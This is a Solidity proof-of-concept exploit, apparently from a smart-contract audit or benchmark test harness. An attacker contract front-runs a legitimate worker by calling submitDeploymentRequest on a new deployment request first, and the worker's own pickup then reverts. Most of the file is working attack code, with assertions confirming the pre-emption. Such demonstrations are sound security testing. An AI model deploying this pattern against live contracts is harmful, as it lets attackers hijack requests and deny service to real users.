// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract AutoPicker_149_L11_r1 {
    function pick(address blueprint, bytes32 projectId, bytes32 requestID) external returns (bool) {
        (bool ok, bytes memory ret) = blueprint.call(
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectId, requestID)
        );
        require(ok, "pick failed");
        return abi.decode(ret, (bool));
    }
}

contract Exploit_149_L11_r1 is ExhibitHarness {
    address internal constant WORKER = address(0xB0B);
    address internal constant USER = address(0xCAFE);

    function _createRequest(uint256 seed) private returns (bytes32 projectId, bytes32 requestID) {
        projectId = bytes32(uint256(keccak256(abi.encode(seed, block.timestamp, USER))));
        vm.prank(USER);
        requestID = blueprint.createProjectIDAndDeploymentRequest(
            projectId,
            "base64Proposal",
            "https://example.com"
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // Legitimate worker registration.
        vm.prank(WORKER);
        blueprint.setWorkerPublicKey(hex"1234");

        // First fresh request: legitimate worker pickup succeeds before attack.
        (bytes32 project1, bytes32 request1) = _createRequest(1);
        vm.prank(WORKER);
        bool okBefore = _probe(
            "worker_submit",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", project1, request1)
        );
        assertTrue(okBefore, "legitimate worker pickup failed before attack");

        // Second fresh request: attacker contract pre-empts the legitimate worker.
        (bytes32 project2, bytes32 request2) = _createRequest(2);

        AutoPicker_149_L11_r1 picker = new AutoPicker_149_L11_r1();
        _attacker(address(picker));

        bool picked = picker.pick(address(blueprint), project2, request2);
        assertTrue(picked, "attacker contract pickup failed");

        // Same legitimate operation on the fresh request now reverts.
        vm.prank(WORKER);
        bool okAfter = _probe(
            "worker_submit",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", project2, request2)
        );
        assertFalse(okAfter, "legitimate worker pickup succeeded after attacker pre-emption");
    }
}
